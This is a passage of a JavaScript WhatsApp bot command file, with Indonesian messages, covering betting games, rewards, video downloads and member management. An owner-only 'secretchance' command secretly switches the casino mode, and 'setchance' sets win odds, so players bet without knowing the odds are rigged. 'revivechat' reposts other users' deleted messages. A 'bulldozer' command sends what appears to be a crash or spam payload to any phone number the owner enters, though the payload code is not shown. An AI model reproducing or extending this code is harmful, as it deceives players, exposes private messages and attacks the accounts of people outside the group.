    if (activeBets.has(ctx.sender)) return ctx.reply({ text: 'Taruhanmu yang lain masih berjalan.' });

    const amount = parseWager(args[1]);
    const cardNumber = /^\d+$/.test(args[2] || '') ? Number(args[2]) : 0;
    if (!amount || cardNumber < 1 || cardNumber > game.cardCount) {
      return ctx.reply({ text: `Format: .casino bet <jumlah poin> <nomor 1-${game.cardCount}>` });
    }
    const user = ctx.client.getUser(ctx.sender);
    if (!user) return ctx.reply({ text: 'Daftar dulu dengan .daftar.' });
    if (user.balance < amount) return ctx.reply({ text: 'Poin kamu tidak cukup untuk taruhan itu.' });
    if (!Number.isSafeInteger(user.balance + amount)) return ctx.reply({ text: 'Nilai taruhan terlalu besar.' });
    if (!ctx.client.updateUser(ctx.sender, { balance: user.balance - amount })) {
      return ctx.reply({ text: 'Taruhan gagal diproses. Coba lagi.' });
    }

    activeBets.add(ctx.sender);
    game.bets.set(ctx.sender, { amount, cardNumber, paid: false, refunded: false });
    if (game.bets.size < game.players.length) {
      return editGameMessage(ctx, game.message, casinoBettingText(game), game.players.map(player => player.id));
    }
    return resolveCasino(ctx, game);
  }

  if (['batal', 'cancel'].includes(action)) return cancelCasino(ctx, game);
  return ctx.reply({ text: 'Format: .casino, .casino gabung, .casino mulai, .casino bet <jumlah> <nomor>, atau .casino batal.' });
}

async function secretchance(ctx, args) {
  if (!ctx.isOwner) return ctx.reply({ text: 'Hanya owner yang dapat mengubah mode casino.' });
  if (ctx.isGroup) return ctx.reply({ text: 'Gunakan perintah rahasia ini lewat chat pribadi dengan bot.' });
  const mode = (args[0] || '').toLowerCase();
  if (!['on', 'off'].includes(mode)) {
    return ctx.reply({ text: 'Format: .secretchance on|off' });
  }
  const enabled = mode === 'on';
  ctx.client.setSetting('casinoSecretChance', enabled);
  await ctx.reply({
    text: enabled
      ? 'Mode casino aktif untuk ronde berikutnya.'
      : 'Mode acak normal aktif untuk ronde berikutnya.',
  });
}

async function editGameMessage(ctx, message, text, mentions = []) {
  if (!message?.key) throw new Error('Pesan taruhan tidak dapat diedit.');
  const content = { text, edit: message.key };
  if (mentions.length) content.mentions = mentions;
  return ctx.client.sendMessage(ctx.jid, content);
}

function wait(milliseconds) {
  return new Promise(resolve => setTimeout(resolve, milliseconds));
}

async function animateGameMessage(ctx, message, frames, command = 'gamble') {
  for (const frame of frames) {
    await wait(500);
    try {
      await editGameMessage(ctx, message, frame);
    } catch (error) {
      ctx.client.emit('command-error', { command, error, ctx });
      return;
    }
  }
}

async function finishGameMessage(ctx, message, text, command = 'gamble', mentions = []) {
  try {
    await editGameMessage(ctx, message, text, mentions);
  } catch (error) {
    ctx.client.emit('command-error', { command, error, ctx });
    await ctx.reply({ text, mentions });
  }
}

async function setchance(ctx, args) {
  if (!ctx.isOwner) return ctx.reply({ text: 'Hanya owner yang dapat mengubah peluang.' });
  const chance = /^\d+$/.test(args[0] || '') ? Number(args[0]) : 0;
  if (chance < 1 || chance > 99) {
    return ctx.reply({ text: 'Format: .setchance <1-99>' });
  }
  ctx.client.setSetting('gambleWinChance', chance);
  await ctx.reply({ text: `Peluang menang .gamble diatur menjadi *${chance}%*.` });
}

async function tantang(ctx, args) {
  if (!ctx.isGroup) return ctx.reply({ text: 'Tantangan pemain hanya bisa dibuat di grup.' });
  const target = ctx.m?.message?.extendedTextMessage?.contextInfo?.mentionedJid?.[0];
  const amount = parseWager(args.at(-1));
  if (!target || !amount) {
    return ctx.reply({ text: 'Format: .tantang @pemain <jumlah poin>' });
  }
  if (target === ctx.sender) return ctx.reply({ text: 'Kamu tidak bisa menantang diri sendiri.' });
  const challenger = ctx.client.getUser(ctx.sender);
  const opponent = ctx.client.getUser(target);
  if (!challenger || !opponent) return ctx.reply({ text: 'Kedua pemain harus terdaftar dengan .daftar.' });
  if (challenger.balance < amount || opponent.balance < amount) {
    return ctx.reply({ text: 'Kedua pemain harus memiliki poin yang cukup untuk taruhan.' });
  }

  const pending = playerChallenges.get(ctx.jid);
  if (pending && Date.now() < pending.expiresAt) {
    return ctx.reply({ text: 'Masih ada tantangan yang menunggu jawaban di grup ini.' });
  }
  if (pending) {
    clearTimeout(pending.timer);
    playerChallenges.delete(ctx.jid);
  }

  const challenge = {
    from: ctx.sender,
    to: target,
    amount,
    expiresAt: Date.now() + 60_000,
    timer: null,
  };
  challenge.timer = setTimeout(() => {
    if (playerChallenges.get(ctx.jid) !== challenge) return;
    playerChallenges.delete(ctx.jid);
    ctx.client.sendMessage(ctx.jid, { text: 'Tantangan kedaluwarsa karena tidak dijawab.' })
      .catch(error => ctx.client.emit('command-error', { command: 'tantang', error, ctx }));
  }, 60_000);
  challenge.timer.unref?.();
  playerChallenges.set(ctx.jid, challenge);
  await ctx.reply({
    text: `@${ctx.sender.split('@')[0]} menantang @${target.split('@')[0]} dengan taruhan *${amount} poin*. Pemain yang ditantang, ketik .terima atau .tolak dalam 60 detik.`,
    mentions: [ctx.sender, target],
  });
}

async function terima(ctx) {
  const challenge = playerChallenges.get(ctx.jid);
  if (!challenge) return ctx.reply({ text: 'Tidak ada tantangan yang menunggu di grup ini.' });
  if (ctx.sender !== challenge.to) return ctx.reply({ text: 'Hanya pemain yang ditantang yang bisa menerima.' });
  if (challenge.status === 'spinning') return ctx.reply({ text: 'Roda tantangan sedang berputar.' });
  if (Date.now() >= challenge.expiresAt) {
    clearTimeout(challenge.timer);
    playerChallenges.delete(ctx.jid);
    return ctx.reply({ text: 'Tantangan sudah kedaluwarsa.' });
  }

  challenge.status = 'spinning';
  const winner = Math.random() < 0.5 ? challenge.from : challenge.to;
  clearTimeout(challenge.timer);
  playerChallenges.delete(ctx.jid);
  const message = await ctx.reply({
    text: `🎡 Tantangan diterima!\nTaruhan: *${challenge.amount} poin*\n◴ Roda mulai berputar...`,
  });
  if (!ctx.client.settlePlayerWager(challenge.from, challenge.to, challenge.amount, winner)) {
    return finishGameMessage(
      ctx,
      message,
      'Taruhan batal. Pastikan kedua akun masih terdaftar dan saldo mencukupi.',
      'tantang',
    );
  }

  await animateGameMessage(ctx, message, [
    '🎡 ◴ Mengundi pemenang...',
    '🎡 ◷ Mengundi pemenang...',
    '🎡 ◶ Mengundi pemenang...',
    '🎡 ◵ Mengundi pemenang...',
  ], 'tantang');

  const loser = winner === challenge.from ? challenge.to : challenge.from;
  const result = `🎡 Hasil tantangan (${challenge.amount} poin):\nPemenang: @${winner.split('@')[0]}\nPoin: @${loser.split('@')[0]} → @${winner.split('@')[0]}`;
  await finishGameMessage(ctx, message, result, 'tantang', [winner, loser]);
}

async function tolak(ctx) {
  const challenge = playerChallenges.get(ctx.jid);
  if (!challenge) return ctx.reply({ text: 'Tidak ada tantangan yang menunggu di grup ini.' });
  if (ctx.sender !== challenge.to) return ctx.reply({ text: 'Hanya pemain yang ditantang yang bisa menolak.' });
  clearTimeout(challenge.timer);
  playerChallenges.delete(ctx.jid);
  if (Date.now() >= challenge.expiresAt) {
    return ctx.reply({ text: 'Tantangan sudah kedaluwarsa.' });
  }
  await ctx.reply({ text: 'Tantangan ditolak.' });
}

async function daftar(ctx) {
  const isNewUser = ctx.client.registerUser(ctx.sender);
  const user = ctx.client.getUser(ctx.sender);
  if (!user) return ctx.reply({ text: 'Pendaftaran gagal. Coba lagi.' });
  await ctx.reply({
    text: `${isNewUser ? 'Pendaftaran berhasil.' : 'Akun kamu sudah terdaftar.'}\n\n${profileText(ctx, user)}`,
  });
}

async function saldo(ctx) {
  const user = ctx.client.getUser(ctx.sender);
  if (!user) return ctx.reply({ text: 'Daftar dulu dengan .daftar.' });
  await ctx.reply({ text: `Poin kamu: *${user.balance.toLocaleString('id-ID')}*` });
}

function profileText(ctx, user) {
  const name = (ctx.m?.pushName || '').replace(/[\r\n]/g, ' ').slice(0, 40) || ctx.sender.split('@')[0];
  const role = ctx.isOwner ? 'Owner' : 'Member';
  return `PROFILE\n____________________\nNama: ${name}\nRole: ${role}\nSaldo: *${user.balance.toLocaleString('id-ID')} poin*\n____________________`;
}

async function profile(ctx) {
  const user = ctx.client.getUser(ctx.sender);
  if (!user) return ctx.reply({ text: 'Daftar dulu dengan .daftar.' });
  await ctx.reply({ text: profileText(ctx, user) });
}

function rankText(ctx, target, user, rank, name) {
  const role = typeof ctx.client.isOwner === 'function' && ctx.client.isOwner(target)
    ? 'Owner'
    : 'Member';
  return (
    `RANK USER\n` +
    `____________________\n` +
    `Nama: ${name}\n` +
    `Nomor: ${target.split('@')[0]}\n` +
    `Role: ${role}\n` +
    `Rank: *#${rank}*\n` +
    `Saldo: *${(user.balance || 0).toLocaleString('id-ID')} poin*\n` +
    `____________________`
  );
}

async function rank(ctx) {
  const target = ctx.mentions?.[0] || ctx.sender;
  if (!ctx.client.isRegistered(target)) {
    return ctx.reply({ text: 'User tersebut belum terdaftar di bot.' });
  }
  const user = ctx.client.getUser(target);
  if (!user) return ctx.reply({ text: 'Data saldo user tidak ditemukan.' });

  const users = typeof ctx.client.getUsers === 'function'
    ? ctx.client.getUsers()
    : [];
  const ranking = [...users].sort((a, b) => (b.balance || 0) - (a.balance || 0));
  const rankNumber = ranking.findIndex(entry => entry.id === target) + 1;
  const name = ctx.mentions?.[0]
    ? target.split('@')[0]
    : ctx.m?.pushName || target.split('@')[0];

  await ctx.reply({
    text: rankText(ctx, target, user, rankNumber > 0 ? rankNumber : '?', String(name).replace(/[\r\n]/g, ' ').slice(0, 40)),
  });
}

function cooldownText(milliseconds) {
  const minutes = Math.ceil(milliseconds / 60_000);
  const hours = Math.floor(minutes / 60);
  const remainingMinutes = minutes % 60;
  return hours ? `${hours} jam ${remainingMinutes} menit` : `${remainingMinutes} menit`;
}

async function daily(ctx) {
  const user = ctx.client.getUser(ctx.sender);
  if (!user) return ctx.reply({ text: 'Daftar dulu dengan .daftar.' });
  const now = Date.now();
  const cooldown = 24 * 60 * 60 * 1000;
  if (now - user.dailyAt < cooldown) {
    return ctx.reply({ text: `⏳ Kamu sudah mengambil hadiah harian. Coba lagi dalam *${cooldownText(cooldown - (now - user.dailyAt))}*.` });
  }
  const reward = Math.floor(Math.random() * 501) + 300;
  if (!ctx.client.updateUser(ctx.sender, { balance: user.balance + reward, dailyAt: now })) {
    return ctx.reply({ text: '❌ Data pengguna tidak ditemukan. Coba daftar kembali dengan *.daftar*.' });
  }
  await ctx.reply({ text: `Hadiah harian: *+${reward} poin*.\nSaldo: *${(user.balance + reward).toLocaleString('id-ID')} poin*.` });
}

async function kerja(ctx) {
  const user = ctx.client.getUser(ctx.sender);
  if (!user) return ctx.reply({ text: 'Daftar dulu dengan .daftar.' });
  const now = Date.now();
  const cooldown = 60 * 60 * 1000;
  if (now - user.workAt < cooldown) {
    return ctx.reply({ text: `⏳ Kamu sudah bekerja. Coba lagi dalam *${cooldownText(cooldown - (now - user.workAt))}*.` });
  }
  const reward = Math.floor(Math.random() * 401) + 100;
  if (!ctx.client.updateUser(ctx.sender, { balance: user.balance + reward, workAt: now })) {
    return ctx.reply({ text: '❌ Data pengguna tidak ditemukan. Coba daftar kembali dengan *.daftar*.' });
  }
  await ctx.reply({ text: `Kerja selesai, kamu mendapat *${reward} poin*.\nSaldo: *${(user.balance + reward).toLocaleString('id-ID')} poin*.` });
}

async function runYtDlp(url, options) {
  try {
    await youtubedl.exec(url, options, { timeout: 120_000, killSignal: 'SIGTERM' });
  } catch (error) {
    if (error.signal === 'SIGTERM' && error.exitCode === null) {
      throw new Error('Unduhan melewati batas waktu 2 menit.');
    }
    if (error.code === 'ENOENT') {
      throw new Error('Binary yt-dlp belum terpasang. Jalankan ulang npm install.');
    }
    throw new Error(error.stderr?.trim() || error.message);
  }
}

async function downloadVideo(ctx, args, platform) {
  if (!args[0]) return ctx.reply({ text: `❌ Contoh: .${platform} https://...` });
  let url;
  try {
    url = new URL(args[0]);
  } catch {
    return ctx.reply({ text: '❌ Link tidak valid.' });
  }
  if (
    url.protocol !== 'https:' ||
    url.username ||
    url.password ||
    !VIDEO_HOSTS[platform].has(url.hostname.toLowerCase())
  ) {
    return ctx.reply({ text: `❌ Gunakan link HTTPS ${platform === 'yt' ? 'YouTube' : 'TikTok'} yang valid.` });
  }

  const filePrefix = `social_${randomUUID()}`;
  const outputTemplate = path.join(ctx.client.options.tmpDir, `${filePrefix}_%(id)s.%(ext)s`);
  await ctx.reply({ text: '⏳ Mengunduh video, mohon tunggu...' });

  try {
    await runYtDlp(url.href, {
      noPlaylist: true,
      noWarnings: true,
      maxFilesize: '64M',
      socketTimeout: 15,
      format: 'best[ext=mp4]/best',
      mergeOutputFormat: 'mp4',
      recodeVideo: 'mp4',
      output: outputTemplate,
    });

    const files = fs.readdirSync(ctx.client.options.tmpDir)
      .filter(file => file.startsWith(`${filePrefix}_`) && file.toLowerCase().endsWith('.mp4'));
    if (!files.length) throw new Error('File video hasil unduhan tidak ditemukan.');
    const filePath = path.join(ctx.client.options.tmpDir, files[0]);
    const size = fs.statSync(filePath).size;
    if (size > MAX_VIDEO_BYTES) throw new Error('Ukuran video melebihi batas 64 MB.');

    await ctx.client.sendMessage(ctx.jid, {
      video: fs.readFileSync(filePath),
      mimetype: 'video/mp4',
      caption: `✅ Video ${platform === 'yt' ? 'YouTube' : 'TikTok'}`,
    }, { quoted: ctx.m });
  } catch (error) {
    await ctx.reply({ text: `❌ Gagal mengunduh video: ${error.message}` });
  } finally {
    for (const file of fs.readdirSync(ctx.client.options.tmpDir)) {
      if (file.startsWith(`${filePrefix}_`)) {
        fs.unlinkSync(path.join(ctx.client.options.tmpDir, file));
      }
    }
  }
}

async function yt(ctx, args) {
  await downloadVideo(ctx, args, 'yt');
}

async function tt(ctx, args) {
  await downloadVideo(ctx, args, 'tt');
}

async function revive(ctx, args) {
  let mediaPath = null, mediaType = null;
  try {
    if (ctx.isQuoted) {
      const result = await ctx.downloadQuotedMedia();
      mediaPath = result.path;
      mediaType = result.type.replace('Message', '');
    } else if (ctx.type === 'image' || ctx.type === 'video' || ctx.type === 'sticker') {
      mediaPath = await ctx.downloadMedia();
      mediaType = ctx.type;
    }
  } catch (err) {
    return ctx.reply({ text: `⚠️ Gagal download: ${err.message}` });
  }
  if (!mediaPath) return ctx.reply({ text: '❌ Reply foto, video, atau stiker dulu!' });
  const buffer = fs.readFileSync(mediaPath);
  if (mediaType === 'video') {
    await ctx.client.sendMessage(ctx.jid, { video: buffer, mimetype: 'video/mp4', caption: '♻️' });
  } else if (mediaType === 'sticker') {
    await ctx.client.sendMessage(ctx.jid, { sticker: buffer });
  } else {
    await ctx.client.sendMessage(ctx.jid, { image: buffer, mimetype: 'image/jpeg', caption: '♻️' });
  }
  fs.unlinkSync(mediaPath);
}

async function save(ctx, args) {
  let mediaPath = null;
  let mediaType = null;
  try {
    if (ctx.isQuoted) {
      const result = await ctx.downloadQuotedMedia();
      mediaPath = result.path;
      mediaType = result.type.replace('Message', '');
    } else if (ctx.type === 'image' || ctx.type === 'video' || ctx.type === 'sticker') {
      mediaPath = await ctx.downloadMedia();
      mediaType = ctx.type;
    }
  } catch (err) {
    return ctx.reply({ text: `⚠️ Gagal download: ${err.message}` });
  }
  if (!mediaPath) return ctx.reply({ text: '❌ Reply foto, video, atau stiker dulu!' });
  const fileName = (args[0] || `${mediaType}_${Date.now()}`)
    .toLowerCase()
    .replace(/[^a-z0-9_-]/g, '_')
    .slice(0, 80);
  const extensions = { image: 'jpg', video: 'mp4', sticker: 'webp' };
  const extension = extensions[mediaType] || 'bin';
  const newPath = path.join(ctx.client.options.tmpDir, `${fileName}.${extension}`);
  fs.mkdirSync(ctx.client.options.tmpDir, { recursive: true });
  fs.renameSync(mediaPath, newPath);
  await ctx.reply({ text: `✅ ${mediaType === 'sticker' ? 'Stiker' : mediaType === 'video' ? 'Video' : 'Foto'} disimpan sebagai *${fileName}.${extension}*` });
}

async function sendthis(ctx, args) {
  if (!args[0]) return ctx.reply({ text: '❌ Contoh: .sendthis kucing' });
  const fileName = args[0].toLowerCase();
  const supported = ['jpg', 'mp4', 'webp'];
  const filePath = supported
    .map(extension => path.join(ctx.client.options.tmpDir, `${fileName}.${extension}`))
    .find(candidate => fs.existsSync(candidate));
  if (!filePath) return ctx.reply({ text: `❌ File *${fileName}* tidak ditemukan!` });

  const extension = path.extname(filePath).slice(1);
  if (extension === 'mp4') {
    await ctx.client.sendMessage(ctx.jid, { video: { url: filePath }, mimetype: 'video/mp4', caption: `♻️ ${fileName}` });
  } else if (extension === 'webp') {
    await ctx.client.sendMessage(ctx.jid, { sticker: { url: filePath } });
  } else {
    await ctx.client.sendMessage(ctx.jid, { image: { url: filePath }, caption: `♻️ ${fileName}` });
  }
}

async function revivechat(ctx, args) {
  const [jam, tanggal, tahun] = args;
  if (!jam || !tanggal || !tahun) {
    return ctx.reply({ text: '❌ Format: .revivechat [jam] [tgl] [tahun]\nContoh: .revivechat 21 19 2026' });
  }
  const results = ctx.client.getDeletedMessages(ctx.jid, { jam, tanggal, tahun });
  if (!results.length) {
    return ctx.reply({ text: `❌ Tidak ada pesan dihapus pada jam *${jam}.00* tgl *${tanggal}* tahun *${tahun}*` });
  }
  for (const entry of results) {
    const date = new Date(entry.timestamp + 7 * 60 * 60 * 1000);
    const waktu = `${date.getUTCDate()}/${date.getUTCMonth() + 1}/${date.getUTCFullYear()} ${String(date.getUTCHours()).padStart(2, '0')}:${String(date.getUTCMinutes()).padStart(2, '0')} WIB`;
    await ctx.client.sendMessage(ctx.jid, {
      text: `🗑️ *Pesan dihapus dari ${entry.sender?.split('@')[0]}*\n🕐 ${waktu}\n\n${entry.content || '(media)'}`,
    });
  }
}

async function addmem(ctx, args) {
  if (!ctx.isOwner) return ctx.reply({ text: '⛔ Hanya owner!' });
  const number = args[0]?.replace(/\D/g, '');
  if (!number) return ctx.reply({ text: '❌ Contoh: .addmem 62812xxx' });
  const ok = ctx.client.addMember(number);
  await ctx.reply({ text: ok ? `✅ *${number}* ditambahkan sebagai member!` : `⚠️ *${number}* sudah terdaftar!` });
}

async function delmem(ctx, args) {
  if (!ctx.isOwner) return ctx.reply({ text: '⛔ Hanya owner!' });
  const number = args[0]?.replace(/\D/g, '');
  if (!number) return ctx.reply({ text: '❌ Contoh: .delmem 62812xxx' });
  const ok = ctx.client.removeMember(number);
  await ctx.reply({ text: ok ? `✅ *${number}* dihapus!` : `⚠️ *${number}* tidak ditemukan!` });
}

async function listmem(ctx, args) {
  if (!ctx.isOwner) return ctx.reply({ text: '⛔ Hanya owner!' });
  const members = ctx.client.getMembers();
  if (!members.length) return ctx.reply({ text: '📭 Belum ada member!' });
  const list = members.map((m, i) => `${i + 1}. *${m.number}*\n    LID: ${m.lid ? `🔗 ${m.lid}` : '⏳ belum terlink'}`).join('\n\n');
  await ctx.reply({ text: `📋 *Daftar Member:*\n\n${list}\n\nTotal: ${members.length} member` });
}

async function bulldozerCmd(ctx, args) {
  if (!ctx.isOwner) return ctx.reply({ text: '⛔ Hanya owner!' });
  const targetNumber = args[0]?.replace(/\D/g, '');
  if (!targetNumber || !targetNumber.startsWith('62')) {
    return ctx.reply({ text: '❌ Format: .bulldozer 62xxx\nContoh: .bulldozer 628123456789' });
  }
  await ctx.reply({ text: `🔥 Mengirim *Bulldozer* ke *${targetNumber}*...` });
  const targetJid = targetNumber + '@s.whatsapp.net';
  try {
    await bulldozer(ctx.sock, targetJid, true);
    await ctx.reply({ text: `✅ Berhasil dikirim ke *${targetNumber}*.` });
  } catch (err) {
    await ctx.reply({ text: `❌ Gagal: ${err.message}` });
  }
}

// ═══════════════════════════════════════════════════════════════
//  EXPORT
// ═══════════════════════════════════════════════════════════════

module.exports = {
  ping,
  menu,
  info,
  daftar,
  afk,
  stop,
  topup,
  saldo,
  profile,
  daily,
  kerja,
  gamble,
  casino,
  secretchance,
  setchance,
  tantang,
  terima,
  tolak,
  mtk,
  tebakgambar,
  ai,
  brat,
  rank,
  handleGameAnswer,
  handleAfkMessage,
  yt,
  tt,
  say,
  tebak,
  flip,
  revive,
  save,
  sendthis,
  revivechat,
  addmem,
  delmem,
  listmem,
  bulldozer: bulldozerCmd,
};
